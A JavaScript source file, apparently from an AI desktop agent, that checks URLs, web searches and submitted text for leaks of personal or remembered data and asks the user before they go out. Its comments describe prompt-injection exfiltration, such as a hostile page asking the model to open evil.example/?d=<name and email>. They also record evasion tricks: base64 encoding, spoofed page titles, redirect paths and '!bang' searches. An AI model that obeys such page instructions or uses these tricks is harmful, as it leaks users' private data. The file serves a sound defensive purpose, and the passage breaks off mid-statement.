'use strict';
// Data leaving without an irreversible click (docs/THREAT-MODEL.md, fix 3).
//
// A web address, a web search, or text typed with Enter into a box on a site
// carries words to whoever runs that site. A hostile page only has to ask the
// model to open evil.example/?d=<the user's name and email>, or to type it into
// a box and press Enter. Nothing there is labelled Send, so the irreversible
// five never see it. This file decides when such an action needs a card:
//
//   (a) open_url and web_search: what the address carries. Only the user's own words (this ask and
//       their earlier ones in the same task) clear anything. The model's goal never does: it is
//       written after the model has read the page (review 2026-12-01). Personal details (an email
//       address, a phone, card or ID number) and anything Nūs remembers always ask.
//       On a site the user named (a name on the SITES list, an address they spelled out, or
//       "open lowes" for lowes.com) the query is read for words they did not say, and the path and
//       keys for remembered facts, personal details and, in keys, screen words.
//       On any other site there is no guessing at encodings: every piece (subdomain, port, path,
//       key, value, fragment) must be a word they said or be on a short fixed list, or it asks.
//   (b) Enter, a submitting type, or after typing a click or Space, in a browser. On a site they
//       did not name it asks; on one they named it asks when the text carries a personal detail or
//       a remembered fact. An address typed into the box is read as an address as well.
//
// Pure functions: the agent passes what it knows (the user's words, the memory
// block, the screen text, the address it last opened, the text it typed since).

const { normKeys, isEnter } = require('./keys');
const PLAIN = require('./plain-words');

// Words that never carry anything: English glue, search filler, address parts.
const STOP = new Set(('a an and are as at be by for from how i in into is it me my of on or our the this that to was what when where which who why with you your ' +
  'please can could would will just some any all get go open find show play search look up about near best top new more full video videos music song songs playlist mix live official ' +
  'www com org net edu gov io co uk us en html htm php aspx index home login signin results watch app apps web site page').split(' '));
const EMAIL = /[\p{L}\p{N}._%+-]+@[\p{L}\p{N}.-]+\.[\p{L}]{2,}/giu;
// Phone, student ID, card-ish: 7+ digits, whatever separates them (an underscore or a slash too).
const LONG_NUMBER = /\d[\d\s().\-_/+,:;]{5,}\d/g;
// Sites by the names people use for them. Places where anyone can publish a page or a form
// (Google Forms and Apps Script, github.io, canva.site) are left out on purpose: a word never
// names them. wide: subdomains count too. path: only there.
const site = (hosts, opts) => Object.assign({ hosts: hosts.split(' ') }, opts);
const MAPS = { path: /^\/maps(?:\/|$)|^\/$/ };
const SITES = {
  youtube: site('youtube.com youtu.be', { wide: true }), yt: site('youtube.com youtu.be', { wide: true }),
  google: site('google.com', { path: /^\/(?:(?:search|maps|travel|finance|imghp)(?:\/|$)|$)/ }), map: site('google.com maps.google.com', MAPS), direction: site('google.com maps.google.com', MAPS),
  gmail: site('mail.google.com'), email: site('mail.google.com outlook.live.com outlook.office.com'), inbox: site('mail.google.com outlook.live.com outlook.office.com'), outlook: site('outlook.live.com outlook.office.com outlook.com'),
  doc: site('docs.google.com', { path: /^\/(?:document|spreadsheets|presentation)\// }), sheet: site('docs.google.com', { path: /^\/spreadsheets\// }), slide: site('docs.google.com', { path: /^\/presentation\// }),
  drive: site('drive.google.com'), calendar: site('calendar.google.com'), gemini: site('gemini.google.com'), classroom: site('classroom.google.com'),
  canvas: site('instructure.com', { wide: true }), github: site('github.com'), reddit: site('reddit.com', { wide: true }), wikipedia: site('wikipedia.org', { wide: true }),
  amazon: site('amazon.com'), ebay: site('ebay.com'), walmart: site('walmart.com'), spotify: site('spotify.com open.spotify.com'), netflix: site('netflix.com'), hulu: site('hulu.com'), twitch: site('twitch.tv'),
  twitter: site('twitter.com x.com'), instagram: site('instagram.com'), facebook: site('facebook.com'), tiktok: site('tiktok.com'), linkedin: site('linkedin.com'), pinterest: site('pinterest.com'), discord: site('discord.com'), whatsapp: site('web.whatsapp.com'),
  quizlet: site('quizlet.com'), coursera: site('coursera.org'), khan: site('khanacademy.org'), chegg: site('chegg.com'), overleaf: site('overleaf.com'), notion: site('notion.so'), stackoverflow: site('stackoverflow.com'),
  chatgpt: site('chatgpt.com'), claude: site('claude.ai'), indeed: site('indeed.com'), yelp: site('yelp.com'), espn: site('espn.com'), bing: site('bing.com'),
};
// Paths that pass the visitor on to another address: never the named site's own place.
const REDIRECT = /^\/(?:url|redirect|redir|l\.php|out|link|away)(?:\/|$)/i;
// Off a named site: address parts that carry nothing, besides STOP. Few, and at most ALLOWED_MAX
// of them in one address, so they cannot be strung into a code.
const ADDRESS_WORDS = new Set('q s k v p search query results wiki list page pages id type category sort order tab keyword keywords term text lang hl view news article articles blog help support docs doc products product shop store jobs courses course main'.split(' '));
const ALLOWED_MAX = 8;
// A word after these is a place to go ("open lowes", "log in to chase", "drills on lowes").
const NAV = /\b(?:go(?: back)? to|head to|open(?: up)?|visit|pull up|log ?in(?:to| to)|sign ?in(?:to| to)|on|from)\s+(?:the\s+|my\s+)?([a-z0-9]+)(?:\s+([a-z0-9]+))?/gi;
// Domains anyone can put a page under: nothing said ever names what sits below them.
const PUBLISH = /(?:^|\.)(?:github\.io|gitlab\.io|pages\.dev|workers\.dev|web\.app|firebaseapp\.com|netlify\.app|vercel\.app|herokuapp\.com|canva\.site|wixsite\.com|blogspot\.com|wordpress\.com|weebly\.com|ngrok\.io|ngrok\.app|repl\.co|replit\.app|glitch\.me|notion\.site|carrd\.co|co\.uk|com\.au)$/;
// Second-level labels under a two-letter country code: example.co.uk is one site.
const SECOND_LEVEL = /^(?:co|com|ac|edu|gov|org|net|ne|or|go|gob|nic)$/;

function clip(s, n) { s = String(s == null ? '' : s).replace(/\s+/g, ' ').trim(); return s.length > n ? s.slice(0, n - 1) + '…' : s; }
function stem(w) { w = w.toLowerCase(); if (w.length > 4 && w.endsWith('ies')) return w.slice(0, -3) + 'y'; if (w.length > 3 && w.endsWith('s') && !w.endsWith('ss')) return w.slice(0, -1); return w; }
const tokensOf = (text) => String(text || '').split(/[^\p{L}\p{N}]+/u).filter(Boolean);

// The plain words of a text: letters only, three or more, not glue, stemmed.
function words(text) {
  const out = new Set();
  for (const tok of tokensOf(text)) {
    if (/\d/.test(tok) || tok.length < 3) continue;
    const w = stem(tok);
    if (!STOP.has(w) && !STOP.has(tok.toLowerCase())) out.add(w);
  }
  return out;
}
// The user's own words as speech writes them: "lo-fi" and "low fi" are "lofi" too, so two
// neighbouring tokens joined count as said (some real address opens
// carried a word the model had spelled the usual way).
function saidWords(text) {
  const out = words(text);
  const toks = tokensOf(String(text || '').toLowerCase()).filter((t) => !/\d/.test(t));
  for (let i = 0; i + 1 < toks.length; i++) { const j = toks[i] + toks[i + 1]; if (j.length >= 4) out.add(stem(j)); }
  return out;
}
// One letter added, dropped or changed in a longer word ("lowfi" and "lofi", "beets" and
// "beats"): a hearing slip, not a different word.
function oneOff(a, b) {
  if (a === b) return true;
  if (Math.min(a.length, b.length) < 4 || Math.abs(a.length - b.length) > 1) return false;
  let i = 0, j = 0, edits = 0;
  while (i < a.length && j < b.length) {
    if (a[i] === b[j]) { i++; j++; continue; }
    if (++edits > 1) return false;
    if (a.length > b.length) i++; else if (b.length > a.length) j++; else { i++; j++; }
  }
  return edits + (a.length - i) + (b.length - j) <= 1;
}
const digits = (s) => String(s).replace(/\D/g, '');
// Email addresses and long numbers: personal details whatever the page calls them.
function identifiers(text) {
  const t = String(text || '');
  const out = new Set();
  for (const m of t.match(EMAIL) || []) out.add(m.toLowerCase());
  for (const m of t.replace(EMAIL, ' ').match(LONG_NUMBER) || []) { const d = digits(m); if (d.length >= 7) out.add(d); }
  return out;
}

// What Nūs remembers, from the memory block a prompt carries: the values, not
// the labels ("- email: a@b.c" -> "a@b.c"), and no header or note lines.
function memoryValues(block) {
  const vals = [];
  for (const raw of String(block || '').split('\n')) {
    const line = raw.replace(/\(Dates from the desktop app[^)]*\)/i, '').trim();
    if (!line || /^about the user\b/i.test(line) || /^\(dates from/i.test(line)) continue;
    let v = line.replace(/^[-*]\s*/, '');
    if (/^saved but private/i.test(v)) continue;
    v = v.replace(/^\(private, ask before using\)\s*/i, '');
    const m = v.match(/^[a-z][a-z .]{0,30}:\s+(.+)$/i);
    vals.push(m ? m[1] : v);
  }
  return vals.join('\n');
}

// The site of an address: its host, the part anyone can register, and what sits in front of it.
function hostOf(url) { try { return new URL(url).hostname.toLowerCase().replace(/\.+$/, '').replace(/^www\./, ''); } catch (_) { return ''; } }
function registrable(host) {
  const h = String(host || '').toLowerCase();
  if (!h || h === 'localhost' || /^[\d.]+$/.test(h) || h.includes(':') || h.startsWith('[')) return h;
  const p = h.split('.').filter(Boolean);
  if (p.length <= 2) return p.join('.');
  const n = SECOND_LEVEL.test(p[p.length - 2]) && p[p.length - 1].length === 2 ? 3 : 2;
  return p.slice(-n).join('.');
}
function subdomain(host) { const reg = registrable(host); const h = String(host || ''); return reg && h !== reg && h.endsWith('.' + reg) ? h.slice(0, h.length - reg.length - 1) : ''; }
// The places the user's own words name: { keys: SITES names said, labels: "open lowes" words,
// hosts: addresses they spelled out }.
function namedIn(request) {
  const text = String(request || '').toLowerCase();
  const said = new Set(tokensOf(text).map(stem));
  const keys = Object.keys(SITES).filter((k) => said.has(stem(k)));
  const labels = new Set();
  for (const m of text.matchAll(NAV)) {
    const w = m[1], x = m[2];
    if (w.length >= 4 && !STOP.has(w)) labels.add(w);
    if (x && !STOP.has(w) && !STOP.has(x) && (w + x).length >= 6) labels.add(w + x);
  }
  const hosts = new Set();
  for (const m of text.matchAll(/(?:https?:\/\/)?((?:[\p{L}\p{N}-]+\.)+\p{L}{2,}|\d{1,3}(?:\.\d{1,3}){3}|localhost)(:\d+)?/gu)) hosts.add(m[1].replace(/^www\./, '') + (m[2] || ''));
  return { keys, labels, hosts };
}
// Did the user name this site, in their own words? url tells the path and the port. The model's
// goal never names a site, a subdomain never does, and a page anyone can publish never does.
function siteNamed(host, ctx, url) {
  if (!host) return false;
  let u;
  try { u = new URL(url || 'https://' + host + '/'); } catch (_) { return false; }
  const n = namedIn(ctx.request);
  if (n.hosts.has(host + (u.port ? ':' + u.port : ''))) return true;
  if (u.port) return false;
  for (const h of n.hosts) if (!h.includes(':') && !/^[\d.]+$/.test(h) && h.includes('.') && registrable(h) === h && !PUBLISH.test(h) && host.endsWith('.' + h)) return true;
  if (REDIRECT.test(u.pathname)) return false;
  for (const k of n.keys) {
    const t = SITES[k];
    if (t.path && !t.path.test(u.pathname)) continue;
    if (t.hosts.some((h) => host === h || (t.wide && host.endsWith('.' + h)))) return true;
  }
  if (host !== registrable(host) || PUBLISH.test(host)) return false;
  const m = /^([a-z0-9]+)\.(?:com|org|edu|gov)$/.exec(host);
  return !!(m && n.labels.has(m[1]));
}
// A site on the list, at a place of its own, whether or not they named it. Its path is its own
// business (wikipedia.org/wiki/...), and nobody who writes a hostile page can read what is asked
// of it. What is searched there is still read word for word.
function knownSite(host, url) {
  let u;
  try { u = new URL(url); } catch (_) { return false; }
  if (u.port || u.username || REDIRECT.test(u.pathname)) return false;
  return Object.values(SITES).some((t) => (!t.path || t.path.test(u.pathname)) && t.hosts.some((h) => host === h || (t.wide && host.endsWith('.' + h))));
}
// Does a window title name a place the user's words name? (A page writes its own title.)
function titleNamed(title, request) {
  const n = namedIn(request);
  const names = new Set([...n.keys, ...n.labels].map(stem));
  return [...words(title)].some((w) => names.has(w));
}

// Decoded until it stops changing (a double-encoded %2540 is an @ too), at most three times.
function decodeAll(s) {
  let t = String(s == null ? '' : s);
  for (let i = 0; i < 3; i++) {
    let n;
    try { n = decodeURIComponent(t.replace(/\+/g, ' ')); } catch (_) { break; }
    if (n === t) break;
    t = n;
  }
  return t;
}
// What an address carries, in parts. ids: the values of keys that hold an id (youtube's v).
const ID_KEYS = /^(?:v|list|id|pid|t)$/i;
function carried(url) {
  let u;
  try { u = new URL(url); } catch (_) { return { values: '', ids: '', keys: '', path: '', sub: '', port: '', user: '' }; }
  const values = [], ids = [], keys = [];
  for (const [k, v] of u.searchParams) { keys.push(k); (ID_KEYS.test(k) ? ids : values).push(v); }
  return { values: decodeAll(values.join(' ')), ids: decodeAll(ids.join(' ')), keys: decodeAll(keys.join(' ')), path: decodeAll(u.pathname + (u.hash ? ' ' + u.hash.slice(1) : '')), sub: subdomain(hostOf(url)), port: u.port, user: decodeAll([u.username, u.password].filter(Boolean).join(' ')) };
}
const allOf = (c) => [c.sub, c.user, c.path, c.keys, c.values, c.ids].filter(Boolean).join(' ');

// -> null, or { why: 'memory' | 'personal' | 'screen' | 'unsaid', words: [..] }.
// text is what would leave. ctx: { request, memory, screenText }.
//   strict: false checks only personal details and remembered facts.
//   numbers: true (7+ digits count as personal), 'long' (only 9+: ids on a named site).
//   unsaid: false never asks only because a word was not said (screen and memory still ask).
function judge(text, ctx, { strict = true, numbers = true, unsaid = true } = {}) {
  const request = String(ctx.request || '');
  const reqWords = saidWords(request);
  const memText = memoryValues(ctx.memory);
  const memWords = words(memText);
  const memIds = identifiers(memText);
  const screenWords = words(ctx.screenText);
  const reqIds = identifiers(request);

  const ids = identifiers(text);
  const remembered = [...ids].filter((id) => memIds.has(id) || (/^\d+$/.test(id) && [...memIds].some((m) => /^\d+$/.test(m) && (m.includes(id) || id.includes(m)))));
  if (remembered.length) return { why: 'memory', words: remembered };
  const personal = [...ids].filter((id) => (/^\d+$/.test(id) ? (numbers === true || id.length >= 9) && !reqIds.has(id) : !reqIds.has(id)));
  if (personal.length) return { why: 'personal', words: personal };

  const out = { memory: [], screen: [], unsaid: [] };
  for (const w of words(String(text).replace(EMAIL, ' '))) {
    if (reqWords.has(w)) continue;
    if (memWords.has(w)) { out.memory.push(w); continue; }
    if (!strict) continue;
    // A hearing slip of a word they said clears it; only after the memory check, so nothing Nūs
    // remembers is let through by a near miss.
    if ([...reqWords].some((r) => oneOff(w, r))) continue;
    if (screenWords.has(w)) { out.screen.push(w); continue; }
    if (unsaid) out.unsaid.push(w);
  }
  if (out.memory.length) return { why: 'memory', words: out.memory };
  if (out.screen.length) return { why: 'screen', words: out.screen };
  if (out.unsaid.length) return { why: 'unsaid', words: out.unsaid };
  return null;
}

// Off a named site: every piece of the address must be a word the user said or be on the short
// list. -> null or { why, words }. No guessing at encodings (review 2026-12-01, second pass).
function strange(text, ctx) {
  const first = judge(text, ctx, { strict: false });
  if (first) return first;
  const request = String(ctx.request || '');
  const raw = new Set(tokensOf(request.toLowerCase()));
  const said = saidWords(request);
  const memWords = words(memoryValues(ctx.memory));
  const screenWords = words(ctx.screenText);
  const out = { memory: [], screen: [], unsaid: [] };
  let allowed = 0;
  for (const tok of tokensOf(text)) {
    const low = tok.toLowerCase(), w = stem(low);
    if (raw.has(low) || said.has(w)) continue;
    if (memWords.has(w)) { out.memory.push(tok); continue; }
    if (!/\d/.test(low) && [...said].some((r) => oneOff(w, r))) continue;
    if (STOP.has(low) || ADDRESS_WORDS.has(low)) { if (++allowed > ALLOWED_MAX) out.unsaid.push(tok); continue; }
    (screenWords.has(w) ? out.screen : out.unsaid).push(tok);
  }
  for (const why of ['memory', 'screen', 'unsaid']) if (out[why].length) return { why, words: out[why] };
  return null;
}

// The address an open_url or web_search will open, the way actions.js builds it.
function addressFor(action, ctx = {}) {
  const name = String(action && action.name || '');
  const a = (action && action.args) || {};
  if (ctx.url) return String(ctx.url);
  if (name === 'web_search') { const q = String(a.query || '').trim(); return q ? 'https://www.google.com/search?q=' + encodeURIComponent(q) : ''; }
  if (name === 'open_url') {
    let url = String(a.url || '').trim();
    if (!url) return '';
    if (!/^https?:\/\//i.test(url)) url = 'https://' + url.replace(/^\/+/, '');
    try { return new URL(url).toString(); } catch (_) { return ''; }
  }
  return '';
}

const BROWSER_PROCESS = /^(?:chrome|chromium|firefox|msedge|brave|opera|vivaldi|arc|librewolf|waterfox|zen|thorium|floorp|iexplore|yandex|whale)$/i;
// Typed text that starts like a web address, however it goes on. Read after tidyAddress, which
// takes off what browsers forgive ("view-source:", "https:evil.net", "//evil.net", a backslash, a
// trailing dot, a full-width dot).
const ADDRESS_START = /^https?:\/\/(?:[^/?#@\s]*@)?(?:localhost|\[[0-9a-f:.]+\]|\d+(?:\.\d+){0,3}|(?:[\p{L}\p{N}_-]+\.)+[\p{L}\p{N}-]{2,})\.?(?::\d*)?(?:[/?#]|$)/iu;
function tidyAddress(text) {
  let t = String(text || '').normalize('NFKC').replace(/[\u3002\uff0e\uff61]/g, '.').trim().replace(/^view-source:/i, '').replace(/\\/g, '/');
  if (/^https?:/i.test(t)) return t.replace(/^(https?):\/*/i, '$1://');
  // A number alone, or a word and a colon, is text ("42", "note: buy milk").
  if (/^\d+$/.test(t) || /^[a-z][a-z0-9+-]*:(?!\d)/i.test(t)) return '';
  return 'https://' + t.replace(/^\/+/, '');
}
// Title separators: hyphen, en and em dash (as escapes), bar, middle dot.
const BROWSER_SUFFIX = /\s*[-–—|]\s*(?:google chrome|chrome|chromium|mozilla firefox|firefox|microsoft\s*edge|edge|brave|opera|vivaldi)\s*$/i;
// The site part of a browser title: "lofi - YouTube - Google Chrome" -> "YouTube".
function titleSite(title) {
  const t = String(title || '').replace(BROWSER_SUFFIX, '').replace(/\s*(?:and \d+ more pages?|\(\d+\))\s*/gi, ' ').trim();
  const parts = t.split(/\s+[-–—|·]\s+/).filter(Boolean);
  return parts.length ? parts[parts.length - 1] : t;
}
// A click into one of these only moves where typing goes.
const FIELD_TYPE = /^(?:edit|combo ?box)$/i;

const WHY = {
  memory: 'something Nūs remembers about you',
  personal: 'a personal detail you did not give in this request',
  screen: 'text from the screen you did not say',
  unsaid: 'words you did not say',
};

// Codes in what is searched for. judge reads words, and these are not words (found 2026-12-02: a name in
// base64 went out in a web search with no card): a long run of letters and digits, several short ones,
// many digits, or a string of one- and two-letter pieces. What people do search for passes: CS 2110,
// GPT4, 1984, 10k. What they said, joined or split, is theirs. -> null or { why, words }.
function codes(text, ctx) {
  const said = tokensOf(String(ctx.request || '').toLowerCase());
  const mine = new Set(said.concat(said.flatMap((w) => w.match(/\d+|[^\d]+/g) || [])));
  for (let i = 0; i + 1 < said.length; i++) mine.add(said[i] + said[i + 1]);
  const onScreen = new Set(tokensOf(String(ctx.screenText || '').toLowerCase())), kept = new Set(tokensOf(memoryValues(ctx.memory).toLowerCase()));
  const memWords = [...words(memoryValues(ctx.memory))].filter((w) => w.length >= 4);
  const year = String(new Date().getFullYear());
  const long = [], mixed = [], bits = [];
  let digitsOut = 0, run = '';
  for (const tok of tokensOf(text)) {
    const low = tok.toLowerCase();
    // A remembered word cut into small pieces, one after another.
    run = low.length <= 3 && !mine.has(low) ? run + low : '';
    const cut = memWords.find((w) => run.includes(w) && !said.includes(w));
    if (cut) return { why: 'memory', words: [cut] };
    if (mine.has(low)) continue;
    // A number or a code that is on the screen, or remembered, came from there.
    if (/\d/.test(low) && low.length >= 3 && low !== year) {
      if (kept.has(low)) return { why: 'memory', words: [tok] };
      if (onScreen.has(low)) return { why: 'screen', words: [tok] };
    }
    const halves = low.match(/\d+|[^\d]+/g) || [];
    if (halves.length > 1 && halves.every((h) => mine.has(h))) continue;
    if (/^\d+$/.test(low)) { digitsOut += low.length; continue; }
    if (/\d/.test(low)) { if (low.length >= 8) long.push(tok); else mixed.push(tok); continue; }
    if (low.length <= 2 && !STOP.has(low)) bits.push(tok);
  }
  if (long.length) return { why: 'unsaid', words: long };
  if (mixed.length > 1) return { why: 'unsaid', words: mixed };
  if (digitsOut >= 8) return { why: 'unsaid', words: ['a number you did not say'] };
  return bits.length > 3 ? { why: 'unsaid', words: bits } : null;
}
// ---- a search the AI only words differently ----
// "find a good laptop for college" searched as "best laptops for college students 2026". Only on a
// search engine, only the query, and only when nothing in it is personal, remembered or read off
// anything. This file says what could pass; the agent then has Windows read the picture the model
// saw and passes it only when none of the new words is on it (agent.js mayReword), and only for the
// first thing a task does, before the model has read anything else.
// Not DuckDuckGo: its "!name" sends the search on to whatever site owns that name.
const ENGINE_ADDRESS = /^https:\/\/(?:www\.)?(?:google|bing)\.com\/search\?q=([^&#]+)$/;
const REWORD = { chars: 100, unsaid: 2, glue: 4 };
// Digits written out are a number too.
const NUMBER_WORDS = new Set('zero one two three four five six seven eight nine ten eleven twelve thirteen fourteen fifteen sixteen seventeen eighteen nineteen twenty thirty forty fifty sixty seventy eighty ninety hundred thousand million billion dot at underscore dash hyphen slash plus'.split(' '));
const squash = (s) => String(s || '').toLowerCase().replace(/[^\p{L}\p{N}]+/gu, '');
const backwards = (s) => Array.from(s).reverse().join('');
// The two spellings of one thing: a shared beginning ("diabetic", "diabetes"), or a letter or two off.
const ROOT = /(?:ings?|ed|ers?|ish|ies|y|es|s)$/;
const rootOf = (w) => { const r = w.replace(ROOT, '').replace(/e$/, ''); return r.length >= 2 ? r : w; };
function alike(a, b) {
  if (a === b || stem(a) === stem(b) || (a.length >= 3 && b.length >= 3 && rootOf(a) === rootOf(b))) return true;
  const short = Math.min(a.length, b.length);
  if (short < 4) return false;
  let n = 0;
  while (n < short && a[n] === b[n]) n += 1;
  return n >= Math.max(4, short - 2) || oneOff(stem(a), stem(b));
}
// Everything in the memory block a new word must not be: the values, the labels and the private line. Only
// the plain labels every block has ("student id:", "email:") say nothing about anyone.
const PLAIN_LABELS = new Set('full first last name email phone number student id school college university course class major year grade city state country address about the user their own saved details facts not instructions use them to personalize and fill forms never read all out but private ask before using'.split(' '));
function memoryTokens(block) {
  const out = new Set();
  for (const line of String(block || '').toLowerCase().split('\n')) {
    const m = /^([-*]?\s*[a-z][a-z .]{0,30}):\s+(.+)$/.exec(line.trim());
    const head = /^about the user\b/.test(line.trim());
    for (const t of tokensOf(m && !head ? m[1] : head ? line : '')) if (!PLAIN_LABELS.has(t)) out.add(t);
    if (!head) for (const t of tokensOf(m ? m[2] : line)) out.add(t);
  }
  return [...out];
}
// The same letters as a camera or an OCR might read them.
const fold = (s) => String(s || '').toLowerCase().replace(/rn/g, 'm').replace(/vv/g, 'w').replace(/[1|!]/g, 'l').replace(/i/g, 'l').replace(/0/g, 'o').replace(/5/g, 's').replace(/[9q]/g, 'g');
function engineQuery(action) {
  const name = String(action && action.name || '');
  const a = (action && action.args) || {};
  if (name === 'web_search') return String(a.query || '');
  const m = name === 'open_url' ? ENGINE_ADDRESS.exec(String(a.url || '').trim()) : null;
  if (!m) return null;
  try { return decodeURIComponent(m[1].replace(/\+/g, ' ')); } catch (_) { return null; }
}
// -> { words, seen, query } (the new words, what they must not be on, the query as it will be opened) or
// null. Sync and pure.
function reworded(action, ctx) {
  const raw0 = engineQuery(action);
  if (!raw0 || !raw0.trim() || raw0.length > REWORD.chars || !/^[A-Za-z0-9 ,.'?&-]+$/.test(raw0)) return null;
  const q = raw0.toLowerCase().replace(/\s+/g, ' ').trim();
  const j = judge(q, ctx);
  if (!j || j.why !== 'unsaid' || codes(q, ctx)) return null;
  const request = String(ctx.request || '');
  const raw = new Set(tokensOf(request.toLowerCase()));
  const said = saidWords(request);
  const year = new Date().getFullYear();
  const fresh = [], used = new Set();
  let mine = 0, glue = 0, years = 0;
  for (const low of tokensOf(q)) {
    const w = stem(low);
    if (STOP.has(low) && !raw.has(low)) { if (++glue > REWORD.glue) return null; continue; }
    if (used.has(w)) return null;      // a word twice is a code, not a search
    used.add(w);
    if (raw.has(low) || said.has(w)) { if (low.length >= 3 && !STOP.has(low)) mine += 1; continue; }
    if (/^\d+$/.test(low)) { if (Math.abs(Number(low) - year) > 1 || ++years > 1) return null; fresh.push(low); continue; }
    if (!/^[a-z]+$/.test(low) || NUMBER_WORDS.has(low)) return null;
    if (low.length < 3 || !(PLAIN.has(low) || PLAIN.has(w))) return null;
    fresh.push(low);
  }
  if (!mine || fresh.filter((w) => !/^\d/.test(w)).length > REWORD.unsaid) return null;
  // Nothing remembered: not a word of the whole block (labels and the private line too), nor one like it,
  // nor run together, split up or backwards.
  const all = squash(q), mineAll = squash(request);
  const memToks = memoryTokens(ctx.memory);
  const hidden = (word, min) => word.length >= min && !mineAll.includes(word) && (all.includes(word) || all.includes(backwards(word)));
  for (const t of memToks) if (!STOP.has(t) && (hidden(t, 4) || fresh.some((w) => alike(w, t) || (t.length === 3 && /^[a-z]+$/.test(t) && w.startsWith(t)) || (w.length === 3 && t.startsWith(w))))) return null;
  for (const t of words(ctx.screenText)) if (hidden(t, 5)) return null;
  return { words: fresh, seen: String(ctx.screenText || ''), query: q };
}
// Is any of the new words, or one like it, among the words Windows read in the picture or the names on
// the screen? An empty read is not an answer. pictureText: every word it read, in order.
const PICTURE_MIN = 4;
function onPicture(cand, pictureText) {
  if (tokensOf(pictureText).length < PICTURE_MIN) return true;
  const text = String(pictureText) + '\n' + String((cand && cand.seen) || '');
  const toks = Array.from(new Set(tokensOf(text.toLowerCase())));
  const run = squash(text), runF = fold(run);
  const year = String(new Date().getFullYear());
  return ((cand && cand.words) || []).some((w) => {
    // This year is on every clock; any other that is on the screen came from it.
    if (/^\d+$/.test(w)) return w !== year && toks.includes(w);
    if (run.includes(w) || run.includes(backwards(w)) || runF.includes(fold(w))) return true;
    return toks.some((s) => alike(w, s) || (w.length >= 7 && s.length >= 5 && twoOff(fold(w), fold(s))));
  });
}
function twoOff(a, b) {
  if (Math.abs(a.length - b.length) > 2) return false;
  let prev = Array.from({ length: b.length + 1 }, (_, i) => i);
  for (let i = 1; i <= a.length; i++) {
    const cur = [i];
    for (let j = 1; j <= b.length; j++) cur[j] = Math.min(prev[j] + 1, cur[j - 1] + 1, prev[j - 1] + (a[i - 1] === b[j - 1] ? 0 : 1));
    prev = cur;
  }
  return prev[b.length] <= 2;
}

function addressCard(action, ctx) {
  const name = String(action && action.name || '');
  const a = (action && action.args) || {};
  const url = addressFor(action, ctx);
  const host = hostOf(url);
  // Text that should be an address and cannot be read as one is not waved through.
  if (!host) return ctx.mustParse ? { title: 'Go to this address?', detail: clip('"' + String(a.url || '') + '" could not be read as an address.', 200), firm: false, leak: 'unsaid' } : null;
  const c = carried(url);
  // DuckDuckGo's "!name" hands the search to another site, from the query, the path or a full-width
  // sign, so it is never a place of its own: every piece is read, and a ! asks.
  const duck = /(?:^|\.)(?:duckduckgo\.com|ddg\.gg|duck\.com)$/.test(host);
  const named = !duck && (name === 'web_search' || siteNamed(host, ctx, url) || knownSite(host, url));
  const found = named
    ? (c.values.trim() && (judge(c.values, ctx, { numbers: 'long' }) || codes(c.values, ctx)))
      || (c.keys.trim() && judge(c.keys, ctx, { unsaid: false, numbers: 'long' }))
      || judge([c.ids, c.path, c.sub].filter(Boolean).join(' '), ctx, { strict: false, numbers: 'long' })
      || (c.user ? { why: 'unsaid', words: [c.user] } : null)
    : strange(allOf(c), ctx) || (c.port && !String(ctx.request || '').includes(':' + c.port) ? { why: 'unsaid', words: [c.port] } : null);
  const bang = duck && /!/.test(allOf(c).normalize('NFKC')) ? { why: 'unsaid', words: ['!'] } : null;
  const hit = found || bang;
  if (!hit) return null;
  const shown = name === 'web_search' ? String(a.query || '') : [c.sub, c.port, c.path.replace(/^\/+$/, ''), c.keys, c.values, c.ids].filter((x) => x && x.trim()).join(' ');
  return {
    title: name === 'web_search' ? 'Search the web for this?' : 'Send this to ' + clip(host, 40) + '?',
    detail: clip('"' + shown + '" goes to ' + host + '. It has ' + WHY[hit.why] + ' (' + hit.words.slice(0, 4).join(', ') + ').', 200),
    firm: false,
    leak: hit.why,
    // What may go through after all, if the picture the model saw does not hold its new words.
    ...(hit.why === 'unsaid' ? { reworded: reworded(action, ctx) } : {}),
  };
}

// -> null (no card) or { title, detail, firm, leak }.
// ctx: { request (the user's own words in this task), memory, screenText, url (the address
//        resolved for this action), siteUrl (the address this task last opened), process,
//        windowTitle, typedText (what this task typed since the last send), targetName, targetType }.
function leakCard(action, ctx = {}) {
  const name = String(action && action.name || '');
  const a = (action && action.args) || {};
  if (name === 'open_url' || name === 'web_search') return addressCard(action, ctx);
  const inBrowser = Boolean(ctx.browser) || BROWSER_PROCESS.test(String(ctx.process || ''));
  if (!inBrowser) return null;
  const typedBefore = String(ctx.typedText || '');
  // After typing, a click on anything but a text box, or Space on whatever has focus, can send it.
  const poke = Boolean(typedBefore.trim()) && ((name === 'click' && !FIELD_TYPE.test(String(ctx.targetType || ''))) || (name === 'press' && /(?:^|\+)space$/.test(normKeys(a.keys))));
  const enter = (name === 'type' && a.submit) || (name === 'press' && isEnter(a.keys));
  if (!enter && !poke) return null;
  const now = name === 'type' ? String(a.text || '') : '';
  // What leaves: everything typed into the box since the last send, and this step's own text.
  const text = [typedBefore, now].filter((x) => x && x.trim()).join(' ').trim();
  // Text typed and sent can be an address (the address bar after Ctrl+L): read as one too.
  for (const t of enter ? [now.trim(), text] : []) {
    const addr = tidyAddress(t);
    if (!t || !ADDRESS_START.test(addr)) continue;
    const asUrl = addressCard({ name: 'open_url', args: { url: addr } }, Object.assign({}, ctx, { url: '', mustParse: true }));
    if (asUrl) return asUrl;
    // Nothing but an address, with nothing in it they did not say, is just a place to go
    // ("youtube.com" in a new tab), whatever page it was typed on.
    if (t === text && !/\s/.test(t) && !strange(allOf(carried(addr)), ctx)) return null;
  }
  // Which site the box is on. The address this task opened says it. Without one, only the
  // window title says it, and a page writes its own title (review 2026-12-01: a page titled
  // "YouTube"), so then screen words ask as well. Known gap: after Hands follows a link off
  // the address it opened, that address still names the site (THREAT-MODEL.md).
  const site = ctx.siteUrl ? hostOf(ctx.siteUrl) : '';
  const siteTitle = titleSite(ctx.windowTitle);
  const byUrl = Boolean(site) && siteNamed(site, ctx, ctx.siteUrl);
  const byTitle = !byUrl && titleNamed(siteTitle, ctx.request);
  const hit = text ? judge(text, ctx, byUrl ? { strict: false } : { unsaid: false }) : null;
  if ((byUrl || byTitle) && !hit) return null;
  const where = site || clip(siteTitle, 40) || 'this site';
  return {
    title: name === 'type' ? 'Type and send this to ' + clip(where, 40) + '?' : poke ? 'Send what was typed to ' + clip(where, 40) + '?' : 'Press Enter on ' + clip(where, 40) + '?',
    detail: hit ? clip((text ? '"' + text + '" ' : '') + 'has ' + WHY[hit.why] + ' (' + hit.words.slice(0, 4).join(', ') + ').', 200)
